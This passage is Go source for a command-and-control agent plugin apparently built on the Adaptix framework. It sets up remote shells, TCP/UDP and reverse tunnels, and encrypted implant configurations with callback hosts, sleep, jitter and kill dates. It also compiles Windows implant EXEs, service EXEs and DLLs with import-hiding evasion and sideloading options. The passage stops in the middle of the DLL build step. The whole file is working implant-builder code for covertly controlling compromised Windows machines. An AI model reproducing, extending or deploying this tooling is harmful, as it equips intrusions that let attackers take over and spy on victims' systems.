package main

import (
	"crypto/aes"
	"crypto/cipher"
	cryptorand "crypto/rand"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"math/big"
	"math/rand/v2"
	"net"
	"os"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/Adaptix-Framework/axc2/v2"
)

type PluginAgent struct{}

const (
	openMalleableTransactionCryptoMarker     = "OMAES1"
	openMalleableSMBTransactionCryptoMarker  = "OMAES2"
	openMalleableTCPTransactionCryptoMarker  = "OMAES3"
	openMalleableDNSTransactionCryptoMarker  = "OMAES4"
	openMalleableUDC2TransactionCryptoMarker = "OMAES5"
)

type ExtenderAgent struct {
	Transport         string
	pendingKeyMu      sync.Mutex
	pendingAgentId    int64
	pendingSessionKey []byte
}

var (
	Ts             adaptix.Teamserver
	ModuleDir      string
	AgentWatermark string
)

func InitPlugin(ts any, moduleDir string, watermark string) adaptix.PluginAgent {
	ModuleDir = moduleDir
	AgentWatermark = watermark
	Ts = ts.(adaptix.Teamserver)
	return &PluginAgent{}
}

func (p *PluginAgent) AgentRestore(agentData adaptix.AgentData) adaptix.AgentFunctions {
	ext := &ExtenderAgent{Transport: string(agentData.CustomData)}
	return makeAgentFunctions(ext)
}

func makeAgentFunctions(ext *ExtenderAgent) adaptix.AgentFunctions {
	return adaptix.AgentFunctions{
		CreateCommand: ext.CreateCommand,
		ProcessData:   ext.ProcessData,
		Encrypt:       ext.Encrypt,
		Decrypt:       ext.Decrypt,
		PackTasks:     PackTasks,
		PivotPackData: PivotPackData,
		TunnelCB: adaptix.TunnelCallbacks{
			ConnectTCP: TunnelMessageConnectTCP,
			ConnectUDP: TunnelMessageConnectUDP,
			WriteTCP:   TunnelMessageWriteTCP,
			WriteUDP:   TunnelMessageWriteUDP,
			Pause:      TunnelMessagePause,
			Resume:     TunnelMessageResume,
			Close:      TunnelMessageClose,
			Reverse:    TunnelMessageReverse,
		},
		TerminalCB: adaptix.TerminalCallbacks{
			Start: TerminalMessageStart,
			Write: TerminalMessageWrite,
			Close: TerminalMessageClose,
		},
	}
}

func transportFromCryptoMarker(marker string) string {
	switch marker {
	case openMalleableTransactionCryptoMarker:
		return "OpenMalleableHTTP"
	case openMalleableSMBTransactionCryptoMarker:
		return "OpenMalleableSMB"
	case openMalleableTCPTransactionCryptoMarker:
		return "OpenMalleableTCP"
	case openMalleableDNSTransactionCryptoMarker:
		return "OpenMalleableDNS"
	case openMalleableUDC2TransactionCryptoMarker:
		return "OpenMalleableUDC2"
	default:
		return ""
	}
}

func splitInterpreterArgs(input string) ([]string, error) {
	var out []string
	var b strings.Builder
	var quote rune
	haveToken := false

	for _, r := range input {
		if quote != 0 {
			if r == quote {
				quote = 0
				haveToken = true
				continue
			}
			b.WriteRune(r)
			haveToken = true
			continue
		}

		if r == '\'' || r == '"' {
			quote = r
			haveToken = true
			continue
		}

		if r == ' ' || r == '\t' || r == '\r' || r == '\n' {
			if haveToken {
				out = append(out, b.String())
				b.Reset()
				haveToken = false
			}
			continue
		}

		b.WriteRune(r)
		haveToken = true
	}

	if quote != 0 {
		return nil, errors.New("unterminated quote in script arguments")
	}
	if haveToken {
		out = append(out, b.String())
	}
	return out, nil
}

/// TUNNEL

func TunnelMessageConnectTCP(channelId int64, tunnelType int, addressType int, address string, port int) adaptix.TaskData {
	var packData []byte
	/// START CODE HERE
	array := []interface{}{COMMAND_TUNNEL_START_TCP, int(uint32(channelId)), tunnelType, address, port}
	packData, _ = PackArray(array)
	/// END CODE HERE
	return adaptix.MakeProxyTask(packData, PRIORITY_TUNNEL_CREATE)
}

func TunnelMessageConnectUDP(channelId int64, tunnelType int, addressType int, address string, port int) adaptix.TaskData {
	var packData []byte
	/// START CODE HERE
	array := []interface{}{COMMAND_TUNNEL_START_UDP, int(uint32(channelId)), address, port}
	packData, _ = PackArray(array)
	/// END CODE HERE
	return adaptix.MakeProxyTask(packData, PRIORITY_TUNNEL_CREATE)
}

func TunnelMessageWriteTCP(channelId int64, data []byte) adaptix.TaskData {
	var packData []byte
	/// START CODE HERE
	array := []interface{}{COMMAND_TUNNEL_WRITE_TCP, int(uint32(channelId)), len(data), data}
	packData, _ = PackArray(array)
	/// END CODE HERE
	return adaptix.MakeProxyTask(packData, PRIORITY_TUNNEL_DATA)
}

func TunnelMessageWriteUDP(channelId int64, data []byte) adaptix.TaskData {
	var packData []byte
	/// START CODE HERE
	array := []interface{}{COMMAND_TUNNEL_WRITE_UDP, int(uint32(channelId)), len(data), data}
	packData, _ = PackArray(array)
	/// END CODE HERE
	return adaptix.MakeProxyTask(packData, PRIORITY_TUNNEL_DATA)
}

func TunnelMessagePause(channelId int64) adaptix.TaskData {
	var packData []byte
	/// START CODE HERE
	array := []interface{}{COMMAND_TUNNEL_PAUSE, int(uint32(channelId))}
	packData, _ = PackArray(array)
	/// END CODE HERE
	return adaptix.MakeProxyTask(packData, PRIORITY_TUNNEL_CREATE)
}

func TunnelMessageResume(channelId int64) adaptix.TaskData {
	var packData []byte
	/// START CODE HERE
	array := []interface{}{COMMAND_TUNNEL_RESUME, int(uint32(channelId))}
	packData, _ = PackArray(array)
	/// END CODE HERE
	return adaptix.MakeProxyTask(packData, PRIORITY_TUNNEL_CREATE)
}

func TunnelMessageClose(channelId int64) adaptix.TaskData {
	var packData []byte
	/// START CODE HERE
	array := []interface{}{COMMAND_TUNNEL_CLOSE, int(uint32(channelId))}
	packData, _ = PackArray(array)
	/// END CODE HERE
	return adaptix.MakeProxyTask(packData, PRIORITY_TUNNEL_CLOSE)
}

func TunnelMessageReverse(tunnelId int64, port int) adaptix.TaskData {
	var packData []byte
	/// START CODE HERE
	array := []interface{}{COMMAND_TUNNEL_REVERSE, int(uint32(tunnelId)), port}
	packData, _ = PackArray(array)
	/// END CODE HERE
	return adaptix.MakeProxyTask(packData, PRIORITY_TUNNEL_CREATE)
}

/// TERMINAL

func TerminalMessageStart(terminalId int64, program string, sizeH int, sizeW int, oemCP int) adaptix.TaskData {
	var packData []byte
	/// START CODE HERE
	programArgs := Ts.TsConvertUTF8toCp(program, oemCP)
	array := []interface{}{COMMAND_SHELL_START, int(uint32(terminalId)), programArgs}
	packData, _ = PackArray(array)
	/// END CODE HERE
	return adaptix.MakeProxyTask(packData, PRIORITY_TUNNEL_CREATE)
}

func TerminalMessageWrite(terminalId int64, oemCP int, data []byte) adaptix.TaskData {
	var packData []byte
	/// START CODE HERE
	dataEncode := Ts.TsConvertUTF8toCp(string(data), oemCP)
	if oemCP > 0 {
		dataEncode = strings.ReplaceAll(dataEncode, "\n", "\r\n")
	}
	array := []interface{}{COMMAND_SHELL_WRITE, int(uint32(terminalId)), len(dataEncode), []byte(dataEncode)}
	packData, _ = PackArray(array)
	/// END CODE HERE
	return adaptix.MakeProxyTask(packData, PRIORITY_TUNNEL_DATA)
}

func TerminalMessageClose(terminalId int64) adaptix.TaskData {
	var packData []byte
	/// START CODE HERE
	array := []interface{}{COMMAND_JOBS_KILL, int(uint32(terminalId))}
	packData, _ = PackArray(array)
	/// END CODE HERE
	return adaptix.MakeProxyTask(packData, PRIORITY_TUNNEL_CLOSE)
}

////// PLUGIN AGENT

type GenerateConfig struct {
	Os                 string   `json:"os"`
	Arch               string   `json:"arch"`
	Format             string   `json:"format"`
	Sleep              string   `json:"sleep"`
	Jitter             int      `json:"jitter"`
	SvcName            string   `json:"svcname"`
	IsKillDate         bool     `json:"is_killdate"`
	Killdate           string   `json:"kill_date"`
	Killtime           string   `json:"kill_time"`
	IsWorkingTime      bool     `json:"is_workingtime"`
	StartTime          string   `json:"start_time"`
	EndTime            string   `json:"end_time"`
	ApiResolution      string   `json:"api_resolution"`
	IatHiding          bool     `json:"iat_hiding"`
	IsSideloading      bool     `json:"is_sideloading"`
	SideloadingContent string   `json:"sideloading_content"`
	DnsResolvers       string   `json:"dns_resolvers"`
	DohResolvers       string   `json:"doh_resolvers"`
	DnsMode            string   `json:"dns_mode"`
	UserAgent          string   `json:"user_agent"`
	UseProxy           bool     `json:"use_proxy"`
	ProxyType          string   `json:"proxy_type"`
	ProxyHost          string   `json:"proxy_host"`
	ProxyPort          int      `json:"proxy_port"`
	ProxyUsername      string   `json:"proxy_username"`
	ProxyPassword      string   `json:"proxy_password"`
	RotationMode       string   `json:"rotation_mode"`
	UDC2BofPaths       []string `json:"udc2_bof_paths"`
	UDC2BofContents    []string `json:"udc2_bof_contents"`
	UDC2BofStrategy    string   `json:"udc2_bof_strategy"`
}

var (
	ObjectDir_openmalleablehttp = "objects_openmalleablehttp"
	ObjectDir_openmalleablesmb  = "objects_openmalleablesmb"
	ObjectDir_openmalleabletcp  = "objects_openmalleabletcp"
	ObjectDir_openmalleabledns  = "objects_openmalleabledns"
	ObjectDir_openmalleableudc2 = "objects_openmalleableudc2"
	ObjectFiles                 = [...]string{
		"Agent", "AgentConfig", "AgentInfo", "ApiLoader", "beacon_functions", "bof_loader", "Boffer", "Commander", "crt",
		"Downloader", "Encoders", "JobsController", "MainAgent", "MemorySaver", "Packer", "PicocCommand", "Pivotter",
		"ProcLoader", "Proxyfire", "std", "utils", "WaitMask",
		"picoc_clibrary", "picoc_debug", "picoc_expression", "picoc_heap", "picoc_include", "picoc_lex", "picoc_parse",
		"picoc_platform", "picoc_table", "picoc_type", "picoc_variable",
		"picoc_cstdlib_ctype", "picoc_cstdlib_errno", "picoc_cstdlib_math", "picoc_cstdlib_stdbool", "picoc_cstdlib_stdio",
		"picoc_cstdlib_stdlib", "picoc_cstdlib_string", "picoc_cstdlib_time",
		"picoc_platform_library_msvc", "picoc_platform_platform_msvc",
	}
	CFlags = "-c -fno-builtin -fno-strict-aliasing -fno-ident -fno-stack-protector -fno-exceptions -fno-strict-overflow -fno-delete-null-pointer-checks -fpermissive -w -masm=intel -fPIC"
	LFlags = "-Os -s -Wl,-s,--gc-sections -static -mwindows"
)

const (
	apiResolutionStandard       = "standard (normal import)"
	apiResolutionGetProcAddress = "GetProcAddress"
	apiResolutionIATHider       = "IAT_Hider"
)

func (c GenerateConfig) APIResolutionMode() string {
	switch c.ApiResolution {
	case apiResolutionGetProcAddress, apiResolutionIATHider, apiResolutionStandard:
		return c.ApiResolution
	}
	if c.IatHiding {
		return apiResolutionIATHider
	}
	return apiResolutionStandard
}

type rsaPublicProfile struct {
	Modulus  string
	Exponent string
}

func listenerRSAPublicKey(listenerMap map[string]any) (rsaPublicProfile, error) {
	publicKey, _ := listenerMap["rsa_public_key"].(string)
	parts := strings.Split(publicKey, ":")
	if len(parts) != 2 || parts[0] == "" || parts[1] == "" {
		return rsaPublicProfile{}, errors.New("rsa_public_key must use modulus:exponent format")
	}
	modulus, ok := new(big.Int).SetString(parts[0], 10)
	if !ok || modulus.BitLen() != 4096 {
		return rsaPublicProfile{}, errors.New("rsa_public_key modulus must be a 4096-bit decimal integer")
	}
	exponent, err := strconv.Atoi(parts[1])
	if err != nil || exponent < 3 || exponent%2 == 0 {
		return rsaPublicProfile{}, errors.New("rsa_public_key exponent must be an odd integer greater than one")
	}
	return rsaPublicProfile{Modulus: modulus.String(), Exponent: strconv.Itoa(exponent)}, nil
}

func encryptAgentConfig(data []byte, key []byte) ([]byte, error) {
	if len(key) != 16 {
		return nil, errors.New("agent config AES key must be 16 bytes")
	}
	iv := make([]byte, aes.BlockSize)
	if _, err := cryptorand.Read(iv); err != nil {
		return nil, err
	}
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	padded := pkcs7Pad(data, aes.BlockSize)
	cipher.NewCBCEncrypter(block, iv).CryptBlocks(padded, padded)
	out := make([]byte, 0, len(iv)+len(padded))
	out = append(out, iv...)
	out = append(out, padded...)
	return out, nil
}

func pkcs7Pad(data []byte, blockSize int) []byte {
	padLen := blockSize - (len(data) % blockSize)
	out := make([]byte, len(data)+padLen)
	copy(out, data)
	for i := len(data); i < len(out); i++ {
		out[i] = byte(padLen)
	}
	return out
}

func pkcs7Unpad(data []byte, blockSize int) ([]byte, error) {
	if len(data) == 0 || len(data)%blockSize != 0 {
		return nil, errors.New("invalid PKCS7 data length")
	}
	padLen := int(data[len(data)-1])
	if padLen == 0 || padLen > blockSize || padLen > len(data) {
		return nil, errors.New("invalid PKCS7 padding")
	}
	for _, b := range data[len(data)-padLen:] {
		if int(b) != padLen {
			return nil, errors.New("invalid PKCS7 padding")
		}
	}
	return data[:len(data)-padLen], nil
}

func AESCBCEncrypt(data []byte, key []byte) ([]byte, error) {
	if len(key) != aes.BlockSize {
		return nil, errors.New("invalid AES key size")
	}
	iv := make([]byte, aes.BlockSize)
	if _, err := cryptorand.Read(iv); err != nil {
		return nil, err
	}
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	padded := pkcs7Pad(data, aes.BlockSize)
	cipher.NewCBCEncrypter(block, iv).CryptBlocks(padded, padded)
	out := make([]byte, 0, len(iv)+len(padded))
	out = append(out, iv...)
	out = append(out, padded...)
	return out, nil
}

func AESCBCDecrypt(data []byte, key []byte) ([]byte, error) {
	if len(key) != aes.BlockSize {
		return nil, errors.New("invalid AES key size")
	}
	if len(data) < aes.BlockSize*2 || (len(data)-aes.BlockSize)%aes.BlockSize != 0 {
		return nil, errors.New("invalid AES frame size")
	}
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	iv := data[:aes.BlockSize]
	ciphertext := data[aes.BlockSize:]
	plain := make([]byte, len(ciphertext))
	copy(plain, ciphertext)
	cipher.NewCBCDecrypter(block, iv).CryptBlocks(plain, plain)
	return pkcs7Unpad(plain, aes.BlockSize)
}

func validateUDC2BOF(coff []byte, arch string) error {
	const (
		coffHeaderSize = 20
		coffSymbolSize = 18
		machineI386    = 0x014c
		machineAMD64   = 0x8664
	)

	if len(coff) < coffHeaderSize {
		return errors.New("UDC2 BOF is too small to be a COFF object")
	}

	machine := binary.LittleEndian.Uint16(coff[0:2])
	expectedMachine := uint16(machineAMD64)
	expectedEntry := "go"
	if arch == "x86" {
		expectedMachine = machineI386
		expectedEntry = "_go"
	}
	if machine != expectedMachine {
		return fmt.Errorf("UDC2 BOF architecture mismatch: selected payload arch is %s, COFF machine is 0x%04x", arch, machine)
	}

	symbolTableOffset := int(binary.LittleEndian.Uint32(coff[8:12]))
	symbolCount := int(binary.LittleEndian.Uint32(coff[12:16]))
	if symbolTableOffset <= 0 || symbolCount <= 0 {
		return errors.New("UDC2 BOF has no COFF symbol table")
	}
	symbolTableSize := symbolCount * coffSymbolSize
	if symbolTableOffset > len(coff) || symbolTableOffset+symbolTableSize > len(coff) {
		return errors.New("UDC2 BOF symbol table is outside the COFF object")
	}
	stringTableOffset := symbolTableOffset + symbolTableSize

	for i := 0; i < symbolCount; i++ {
		symOffset := symbolTableOffset + (i * coffSymbolSize)
		var name string
		if binary.LittleEndian.Uint32(coff[symOffset:symOffset+4]) == 0 {
			stringOffset := int(binary.LittleEndian.Uint32(coff[symOffset+4 : symOffset+8]))
			if stringTableOffset+4 <= len(coff) && stringOffset >= 4 && stringTableOffset+stringOffset < len(coff) {
				start := stringTableOffset + stringOffset
				end := start
				for end < len(coff) && coff[end] != 0 {
					end++
				}
				name = string(coff[start:end])
			}
		} else {
			raw := coff[symOffset : symOffset+8]
			end := 0
			for end < len(raw) && raw[end] != 0 {
				end++
			}
			name = string(raw[:end])
		}
		if name == expectedEntry {
			return nil
		}
	}

	return fmt.Errorf("UDC2 BOF entry symbol %q not found", expectedEntry)
}

type udc2BofConfig struct {
	Name    string
	Content []byte
}

func baseName(path string) string {
	path = strings.TrimSpace(path)
	if path == "" {
		return ""
	}
	index := strings.LastIndexAny(path, `/\`)
	if index >= 0 && index+1 < len(path) {
		return path[index+1:]
	}
	return path
}

func decodeUDC2Bofs(contents []string, paths []string, arch string) ([]udc2BofConfig, error) {
	bofs := make([]udc2BofConfig, 0, len(contents))
	for i, encoded := range contents {
		encoded = strings.TrimSpace(encoded)
		if encoded == "" {
			continue
		}
		label := fmt.Sprintf("index %d", i)
		name := fmt.Sprintf("bof-%d", i+1)
		if i < len(paths) && strings.TrimSpace(paths[i]) != "" {
			path := strings.TrimSpace(paths[i])
			label = fmt.Sprintf("%q at index %d", path, i)
			if pathName := baseName(path); pathName != "" {
				name = pathName
			}
		}
		bofContent, err := base64.StdEncoding.DecodeString(encoded)
		if err != nil {
			return nil, fmt.Errorf("decode UDC2 BOF %s: %w", label, err)
		}
		if len(bofContent) == 0 {
			return nil, fmt.Errorf("UDC2 BOF %s is empty", label)
		}
		if err := validateUDC2BOF(bofContent, arch); err != nil {
			return nil, fmt.Errorf("UDC2 BOF %s: %w", label, err)
		}
		bofs = append(bofs, udc2BofConfig{Name: name, Content: bofContent})
	}
	if len(bofs) == 0 {
		return nil, errors.New("at least one UDC2 BOF is required")
	}
	return bofs, nil
}

func udc2BofStrategy(generateConfig GenerateConfig) (int, error) {
	strategy := strings.TrimSpace(generateConfig.UDC2BofStrategy)
	switch strategy {
	case "round_robin":
		return 0, nil
	case "fallback":
		return 1, nil
	case "random":
		return 2, nil
	default:
		return 0, fmt.Errorf("UDC2 BOF strategy must be round_robin, fallback or random, got %q", strategy)
	}
}

func hostRotationMode(mode string, allowRandom bool) (int, error) {
	switch strings.TrimSpace(mode) {
	case "", "round_robin":
		return 0, nil
	case "fallback":
		return 1, nil
	case "random":
		if allowRandom {
			return 2, nil
		}
	}
	if allowRandom {
		return 0, fmt.Errorf("rotation mode must be round_robin, fallback or random")
	}
	return 0, fmt.Errorf("rotation mode must be round_robin or fallback")
}

func (p *PluginAgent) GenerateProfiles(profile adaptix.BuildProfile) ([][]byte, error) {
	var agentProfiles [][]byte

	for _, transportProfile := range profile.ListenerProfiles {

		var listenerMap map[string]any
		if err := json.Unmarshal(transportProfile.Profile, &listenerMap); err != nil {
			return nil, err
		}

		/// START CODE HERE

		var (
			generateConfig GenerateConfig
			params         []interface{}
		)

		err := json.Unmarshal([]byte(profile.AgentConfig), &generateConfig)
		if err != nil {
			return nil, err
		}

		agentWatermark, err := strconv.ParseInt(AgentWatermark, 16, 64)
		if err != nil {
			return nil, err
		}

		kill_date := 0
		if generateConfig.IsKillDate {
			dt := generateConfig.Killdate + " " + generateConfig.Killtime
			t, err := time.Parse("02.01.2006 15:04:05", dt)
			if err != nil {
				err = errors.New("Invalid date format, use: 'DD.MM.YYYY hh:mm:ss'")
				return nil, err
			}
			kill_date = int(t.Unix())
		}

		working_time := 0
		if generateConfig.IsWorkingTime {
			t := generateConfig.StartTime + "-" + generateConfig.EndTime
			working_time, err = parseStringToWorkingTime(t)
			if err != nil {
				return nil, err
			}
		}

		sleepSeconds, err := parseDurationToSeconds(generateConfig.Sleep)
		if err != nil {
			return nil, err
		}

		lWatermark, _ := strconv.ParseInt(transportProfile.Watermark, 16, 64)

		params = append(params, int(agentWatermark))
		params = append(params, kill_date)
		params = append(params, working_time)
		params = append(params, sleepSeconds)
		params = append(params, generateConfig.Jitter)
		params = append(params, int(lWatermark))

		protocol, _ := listenerMap["protocol"].(string)
		configKey := make([]byte, 16)
		if _, err := cryptorand.Read(configKey); err != nil {
			return nil, err
		}
		transportKey := make([]byte, 16)
		copy(transportKey, configKey)
		if keyHex, _ := listenerMap["encrypt_key"].(string); keyHex != "" {
			keyBytes, err := hex.DecodeString(keyHex)
			if err != nil {
				return nil, fmt.Errorf("invalid listener encrypt_key: %w", err)
			}
			if len(keyBytes) != 16 {
				return nil, errors.New("listener encrypt_key must decode to 16 bytes")
			}
			copy(transportKey, keyBytes)
		}
		switch protocol {

		case "OpenMalleableHTTP":
			rsaPublicKey, err := listenerRSAPublicKey(listenerMap)
			if err != nil {
				return nil, err
			}

			lines, _ := listenerMap["callback_addresses"].([]interface{})
			HostHeaderRaw, _ := listenerMap["host_header"].([]interface{})
			Ssl, _ := listenerMap["ssl"].(bool)

			var Hosts []string
			var Ports []int
			for _, i_line := range lines {
				line := strings.TrimSpace(i_line.(string))
				if line == "" {
					continue
				}
				host, portStr, _ := net.SplitHostPort(line)
				port, _ := strconv.Atoi(portStr)
				Hosts = append(Hosts, host)
				Ports = append(Ports, port)
			}
			c2Count := len(Hosts)

			var HostHeaders []string
			for _, i_line := range HostHeaderRaw {
				hh := strings.TrimSpace(i_line.(string))
				if hh != "" {
					HostHeaders = append(HostHeaders, hh)
				}
			}

			rotationMode, err := hostRotationMode(generateConfig.RotationMode, true)
			if err != nil {
				return nil, err
			}

			malleableProfileText, _ := listenerMap["malleable_profile_text"].(string)
			if malleableProfileText == "" {
				return nil, errors.New("malleable profile text is required")
			}

			params = append(params, 1) // malleable mode flag
			params = append(params, Ssl)
			params = append(params, c2Count)
			for i := 0; i < c2Count; i++ {
				params = append(params, Hosts[i])
				params = append(params, Ports[i])
			}
			params = append(params, len(HostHeaders))
			for _, hh := range HostHeaders {
				params = append(params, hh)
			}
			params = append(params, rotationMode)
			proxyType := 0
			if generateConfig.UseProxy {
				if generateConfig.ProxyType == "https" {
					proxyType = 2
				} else {
					proxyType = 1
				}
			}
			params = append(params, proxyType)
			params = append(params, generateConfig.ProxyHost)
			params = append(params, generateConfig.ProxyPort)
			params = append(params, generateConfig.ProxyUsername)
			params = append(params, generateConfig.ProxyPassword)
			params = append(params, malleableProfileText)
			params = append(params, rsaPublicKey.Modulus)
			params = append(params, rsaPublicKey.Exponent)

		case "OpenMalleableSMB":
			rsaPublicKey, err := listenerRSAPublicKey(listenerMap)
			if err != nil {
				return nil, err
			}

			pipename, _ := listenerMap["pipename"].(string)
			pipename = "\\\\.\\pipe\\" + pipename

			params = append(params, pipename)
			params = append(params, rsaPublicKey.Modulus)
			params = append(params, rsaPublicKey.Exponent)

		case "OpenMalleableTCP":
			rsaPublicKey, err := listenerRSAPublicKey(listenerMap)
			if err != nil {
				return nil, err
			}

			prepend, _ := listenerMap["prepend_data"].(string)
			port, _ := listenerMap["port_bind"].(float64)

			params = append(params, prepend)
			params = append(params, int(port))
			params = append(params, rsaPublicKey.Modulus)
			params = append(params, rsaPublicKey.Exponent)

		case "OpenMalleableDNS":
			rsaPublicKey, err := listenerRSAPublicKey(listenerMap)
			if err != nil {
				return nil, err
			}
			userAgent := generateConfig.UserAgent
			if userAgent == "" {
				userAgent = "Mozilla/5.0 (Windows NT 6.2; rv:20.0) Gecko/20121202 Firefox/20.0"
			}
			dnsParams, err := buildDNSProfileParams(generateConfig, listenerMap, userAgent)
			if err != nil {
				return nil, err
			}
			params = append(params, dnsParams...)
			params = append(params, rsaPublicKey.Modulus)
			params = append(params, rsaPublicKey.Exponent)

		case "OpenMalleableUDC2":
			rsaPublicKey, err := listenerRSAPublicKey(listenerMap)
			if err != nil {
				return nil, err
			}
			udc2Bofs, err := decodeUDC2Bofs(generateConfig.UDC2BofContents, generateConfig.UDC2BofPaths, generateConfig.Arch)
			if err != nil {
				return nil, err
			}
			strategy, err := udc2BofStrategy(generateConfig)
			if err != nil {
				return nil, err
			}
			params = append(params, strategy)
			params = append(params, len(udc2Bofs))
			for _, bof := range udc2Bofs {
				params = append(params, bof.Name)
				params = append(params, len(bof.Content))
				params = append(params, bof.Content)
			}
			params = append(params, rsaPublicKey.Modulus)
			params = append(params, rsaPublicKey.Exponent)

		default:
			return nil, fmt.Errorf("protocol %q is not supported by OpenMalleableAgent", protocol)
		}

		packedParams, err := PackArray(params)
		if err != nil {
			return nil, err
		}

		var profileArray []interface{}
		cryptParams, err := encryptAgentConfig(packedParams, configKey)
		if err != nil {
			return nil, err
		}
		profileArray = []interface{}{len(cryptParams), cryptParams, configKey, transportKey}
		packedProfile, err := PackArray(profileArray)
		if err != nil {
			return nil, err
		}

		profileString := ""
		for _, b := range packedProfile {
			profileString += fmt.Sprintf("\\x%02x", b)
		}
		agentProfiles = append(agentProfiles, []byte(profileString))

		/// END CODE HERE
	}
	return agentProfiles, nil
}

func (p *PluginAgent) BuildPayload(profile adaptix.BuildProfile, agentProfiles [][]byte) ([]byte, string, error) {
	var (
		Filename string
		Payload  []byte
	)

	/// START CODE HERE

	if len(profile.ListenerProfiles) != 1 || len(agentProfiles) != 1 {
		return nil, "", errors.New("only one listener profile is supported")
	}
	listenerProfile := profile.ListenerProfiles[0].Profile
	agentProfile := agentProfiles[0]

	var listenerMap map[string]any
	if err := json.Unmarshal(listenerProfile, &listenerMap); err != nil {
		return nil, "", err
	}

	var (
		generateConfig GenerateConfig
		ConnectorFile  string
		ObjectDir      string
		Compiler       string
		Ext            string
		stubPath       string
		buildPath      string
		cmdConfig      string
	)

	cFlags := CFlags
	lFlags := LFlags
	postLibs := ""

	err := json.Unmarshal([]byte(profile.AgentConfig), &generateConfig)
	if err != nil {
		return nil, "", err
	}
	apiResolution := generateConfig.APIResolutionMode()

	// IAT Hiding: -nostdlib eliminates CRT, custom crt.cpp provides replacements
	if apiResolution == apiResolutionIATHider {
		cFlags += " -DIAT_HIDING"
		lFlags += " -nostdlib -nostartfiles -nodefaultlibs"
	} else if apiResolution == apiResolutionGetProcAddress {
		cFlags += " -DAPI_RESOLUTION_GETPROCADDRESS"
	}

	currentDir := ModuleDir
	tempDir, err := os.MkdirTemp("", "ax-*")
	if err != nil {
		return nil, "", err
	}

	protocol, _ := listenerMap["protocol"].(string)
	if protocol == "OpenMalleableHTTP" {
		ObjectDir = ObjectDir_openmalleablehttp
		ConnectorFile = "ConnectorOpenMalleableHTTP"
	} else if protocol == "OpenMalleableSMB" {
		ObjectDir = ObjectDir_openmalleablesmb
		ConnectorFile = "ConnectorOpenMalleableSMB"
	} else if protocol == "OpenMalleableTCP" {
		ObjectDir = ObjectDir_openmalleabletcp
		ConnectorFile = "ConnectorOpenMalleableTCP"
	} else if protocol == "OpenMalleableDNS" {
		ObjectDir = ObjectDir_openmalleabledns
		ConnectorFile = "ConnectorOpenMalleableDNS"
	} else if protocol == "OpenMalleableUDC2" {
		ObjectDir = ObjectDir_openmalleableudc2
		ConnectorFile = "ConnectorUDC2"
	} else {
		return nil, "", fmt.Errorf("protocol %q is not supported by OpenMalleableAgent", protocol)
	}
	if apiResolution == apiResolutionIATHider {
		ObjectDir += "_dfr"
	} else if apiResolution == apiResolutionGetProcAddress {
		ObjectDir += "_gpa"
	} else {
		postLibs += " -ladvapi32 -liphlpapi -lws2_32 -lpsapi -lwininet -lntdll"
	}
	_ = Ts.TsAgentBuildLog(profile.BuilderId, adaptix.BUILD_LOG_INFO, fmt.Sprintf("Protocol: %s, Connector: %s", protocol, ConnectorFile))

	if generateConfig.Arch == "x86" {
		Compiler = "i686-w64-mingw32-g++"
		Ext = ".x86.o"
		stubPath = currentDir + "/" + ObjectDir + "/stub.x86.bin"
		Filename = "agent.x86"
	} else {
		Compiler = "x86_64-w64-mingw32-g++"
		Ext = ".x64.o"
		stubPath = currentDir + "/" + ObjectDir + "/stub.x64.bin"
		Filename = "agent.x64"
	}

	svcName := ""
	for _, char := range generateConfig.SvcName {
		svcName += fmt.Sprintf("\\x%02x", char)
	}

	agentProfileSize := len(agentProfile) / 4
	profileHeader := fmt.Sprintf("#define PROFILE \"%s\"\n#define PROFILE_SIZE %d\n", string(agentProfile), agentProfileSize)
	profileHeaderPath := tempDir + "/profile_data.h"
	if err = os.WriteFile(profileHeaderPath, []byte(profileHeader), 0600); err != nil {
		_ = os.RemoveAll(tempDir)
		return nil, "", fmt.Errorf("write profile header: %w", err)
	}
	if generateConfig.Format == "Service Exe" {
		cmdConfig = fmt.Sprintf("%s %s -include %s -DBUILD_SVC -DSERVICE_NAME='\"%s\"' %s/config.cpp -o %s/config.o", Compiler, cFlags, profileHeaderPath, svcName, ObjectDir, tempDir)
	} else {
		cmdConfig = fmt.Sprintf("%s %s -include %s %s/config.cpp -o %s/config.o", Compiler, cFlags, profileHeaderPath, ObjectDir, tempDir)
	}
	_ = Ts.TsAgentBuildLog(profile.BuilderId, adaptix.BUILD_LOG_INFO, "Compiling configuration...")

	var buildArgsConfig []string
	buildArgsConfig = append(buildArgsConfig, "-c", cmdConfig)
	err = Ts.TsAgentBuildExecute(profile.BuilderId, currentDir, "sh", buildArgsConfig...)
	if err != nil {
		_ = os.RemoveAll(tempDir)
		return nil, "", err
	}
	_ = Ts.TsAgentBuildLog(profile.BuilderId, adaptix.BUILD_LOG_SUCCESS, "Configuration compiled successfully")

	Files := tempDir + "/config.o "
	Files += ObjectDir + "/" + ConnectorFile + Ext + " "
	for _, ofile := range ObjectFiles {
		Files += ObjectDir + "/" + ofile + Ext + " "
	}
	if protocol == "OpenMalleableDNS" {
		Files = appendDNSObjectFiles(Files, ObjectDir, Ext)
	}
	if protocol == "OpenMalleableHTTP" {
		Files += ObjectDir + "/openmalleable" + Ext + " "
	}
	if protocol == "OpenMalleableHTTP" || protocol == "OpenMalleableSMB" || protocol == "OpenMalleableTCP" || protocol == "OpenMalleableDNS" || protocol == "OpenMalleableUDC2" {
		Files += ObjectDir + "/TinyRSA" + Ext + " "
	}

	if generateConfig.Format == "Exe" {
		Files += ObjectDir + "/main" + Ext
		buildPath = tempDir + "/file.exe"
		Filename += ".exe"
		if apiResolution == apiResolutionIATHider {
			if generateConfig.Arch == "x86" {
				lFlags += " -Wl,-e,_WinMain@16"
			} else {
				lFlags += " -Wl,-e,WinMain"
			}
		}
	} else if generateConfig.Format == "Service Exe" {
		Files += ObjectDir + "/main_service" + Ext
		buildPath = tempDir + "/svc.exe"
		Filename = "svc_" + Filename + ".exe"
		if apiResolution == apiResolutionIATHider {
			postLibs += " -ladvapi32"
			if generateConfig.Arch == "x86" {
				lFlags += " -Wl,-e,_main"
			} else {
				lFlags += " -Wl,-e,main"
			}
		}
	} else if generateConfig.Format == "DLL" {
		Files += ObjectDir + "/main_dll" + Ext
		lFlags += " -shared"
		buildPath = tempDir + "/file.dll"
		Filename += ".dll"
